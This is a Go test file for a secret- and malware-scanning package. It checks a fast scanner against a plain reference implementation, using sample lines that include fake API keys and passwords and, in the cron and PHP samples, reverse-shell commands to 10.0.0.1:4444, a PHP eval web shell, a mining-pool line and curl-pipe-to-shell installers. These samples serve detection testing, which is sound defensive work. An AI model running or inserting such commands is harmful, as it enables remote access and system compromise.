package contentscan

import (
	"bytes"
	"reflect"
	"strings"
	"testing"
)

// scanPlainly is Scan as it was first written: every pattern run on every
// line. It is slow and plainly right, and is kept to check the fast one
// against.
func scanPlainly(p string, data []byte) []Hit {
	if len(data) == 0 {
		return nil
	}
	if i := bytes.IndexByte(data[:min(len(data), 4096)], 0); i >= 0 {
		return nil
	}
	if p == "etc/ld.so.preload" && len(bytes.TrimSpace(data)) == 0 {
		return nil
	}
	var out []Hit
	per := map[string]int{}
	type place struct {
		line int
		kind Kind
	}
	seen := map[place]bool{}
	for li, line := range bytes.Split(data, []byte("\n")) {
		if len(line) > 4096 {
			line = line[:4096]
		}
		text := string(line)
		for _, r := range rules {
			if per[r.name] >= 5 || r.only != nil && !r.only(p) {
				continue
			}
			m := r.re.FindStringSubmatch(text)
			if m == nil {
				continue
			}
			if r.keep != nil && !r.keep(m[r.group]) {
				continue
			}
			h := Hit{Kind: r.kind, Rule: r.name, What: r.what, Path: p, Line: li + 1, Confidence: r.conf}
			switch r.name {
			case "password-in-settings":
				if comment(text) {
					continue
				}
				h.Name = clipName(m[1])
			case "address-with-password":
				if comment(text) || exampleAddress.MatchString(m[0]) {
					continue
				}
			case "private-key":
				if strings.Contains(p, "snakeoil") {
					h.Confidence = Likely
				}
			}
			key := place{li, r.kind}
			if seen[key] {
				continue
			}
			seen[key] = true
			per[r.name]++
			out = append(out, h)
		}
	}
	return out
}

// samples holds one line for every rule, each as its provider writes it,
// and the cases a shortcut is most likely to get wrong. Every value that
// looks like a key is put together when the test runs, so that nothing in
// this file is one.
var samples = func() []struct{ path, text string } {
	const dashes = "-----"
	key := dashes + "BEGIN OPENSSH PRIV" + "ATE KEY" + dashes + "\n"
	plain := dashes + "BEGIN PRIV" + "ATE KEY" + dashes + "\n"
	aws := "AK" + "IA" + upper(16)
	word := made("", 16)
	return []struct{ path, text string }{
		{"app/id_rsa", key},
		{"etc/ssl/private/ssl-cert-snakeoil.key", plain},
		{"app/key.ppk", "PuTTY-User-Key-File-3: ssh-ed25519\n"},
		{"app/.env", "AWS_ACCESS_KEY_ID=" + aws + "\nAws_Secret_Access_Key = " + made("", 40) + "\n"},
		{"app/.env", "GH=" + made("gh"+"p_", 36) + "\nGL=" + made("gl"+"pat-", 24) + "\nS=" + made("xo"+"xb-", 28) + "\n"},
		{"app/notes.txt", "https://hooks.slack" + ".com/services/T0AAAAAAA/B0BBBBBBB/" + made("", 24) + "\n" + made("sk"+"_live_", 26) + "\n" + made("AI"+"za", 35) + "\n"},
		{"app/sa.json", `{"type" : "service_account", "project_id": "x"}` + "\n"},
		{"app/.npmrc", "//registry.npmjs.org/:_auth" + "Token=" + made("", 28) + "\n" + made("np"+"m_", 36) + "\n"},
		{"app/.pypirc", "password = " + made("pypi-AgEIcHlw"+"aS5vcmc", 48) + "\n"},
		{"app/.env", "SG=" + made("S"+"G.", 22) + "." + made("", 43) + "\nA=" + made("sk-"+"ant-", 36) + "\nO=" + made("sk-"+"proj-", 22) + "T3Blbk" + "FJ" + made("", 22) + "\nH=" + made("h"+"f_", 36) + "\n"},
		{"app/conn.txt", "DefaultEndpointsProtocol=https;Account" + "Key=" + made("", 88) + "==\n"},
		{"root/.docker/config.json", `{"auths":{"r.example":{"au` + `th":"` + made("", 24) + `=="}}}` + "\n"},
		{"root/.git-credentials", "https://ada:" + word + "@git.example.com\n"},
		{"app/settings.yaml", "db: postgres://shop:" + word + "@db.internal:5432/shop\n# db: postgres://shop:" + word + "@db.internal/shop\n"},
		{"root/.netrc", "machine git.example.com login ada PASSWORD " + word + "\n"},
		{"app/config/settings.yaml", "Db_Password: " + word + "\napi-key = \"" + word + "\"\n# password: " + word + "\nAuthToken: " + word + "\n"},
		{"var/www/wp-config.php", "define( 'DB_PASSWORD', '" + word + "' );\nDEFINE('AUTH_KEY', '" + word + "');\n"},
		{"etc/cron.d/x", "* * * * * /tmp/x -o Stratum+TCP://pool.example.com:3333\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\nnc 10.0.0.1 4444 -e /bin/sh\nsocat exec:'bash -li',pty tcp:10.0.0.1:4444\n"},
		{"var/www/x.php", "<?php EVAL(base64_decode($_POST['c'])); ?>\n"},
		{"etc/profile.d/x.sh", "curl -fsSL https://example.com/install.sh | sh\nwget -qO- https://example.com/a | sudo bash\n"},
		{"tmp/eicar.txt", `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*` + "\n"},
		// Letters from outside the basic alphabet that a pattern ignoring
		// case takes for ours: a long s, a Kelvin sign.
		{"app/config/settings.yaml", "db_pa\u017f\u017fword: " + word + "\napi_\u212aey: " + word + "\n"},
		{"etc/cron.d/x", "x \u017ftratum://pool.example.com:3333\n"},
		// A line longer than is read, with the key past the end of what is.
		{"app/.env", strings.Repeat("x", 4090) + aws + "\n" + aws + "\n"},
		// More than five of one kind, and a file with no line ending.
		{"app/.env", strings.Repeat("K="+aws+"\n", 8) + "L=" + aws},
		{"app/.env", "\n\n\n"},
	}
}()

// The fast scan finds exactly what the plain one finds, in the same order.
func TestTheFastScanFindsWhatThePlainOneFinds(t *testing.T) {
	found := map[string]bool{}
	for _, s := range samples {
		got, want := Scan(s.path, []byte(s.text)), scanPlainly(s.path, []byte(s.text))
		if !reflect.DeepEqual(got, want) {
			t.Errorf("%s:\n fast  %+v\n plain %+v", s.path, got, want)
		}
		for _, h := range want {
			found[h.Rule] = true
		}
	}
	// Every rule is exercised by the samples, so a wrong piece of plain
	// text for any of them shows up here.
	for _, r := range rules {
		if !found[r.name] {
			t.Errorf("no sample makes the rule %s match", r.name)
		}
	}
}

func FuzzFastScanMatchesPlain(f *testing.F) {
	for _, s := range samples {
		f.Add(s.path, []byte(s.text))
	}
	f.Fuzz(func(t *testing.T, p string, data []byte) {
		if got, want := Scan(p, data), scanPlainly(p, data); !reflect.DeepEqual(got, want) {
			t.Fatalf("%q:\n fast  %+v\n plain %+v", p, got, want)
		}
	})
}
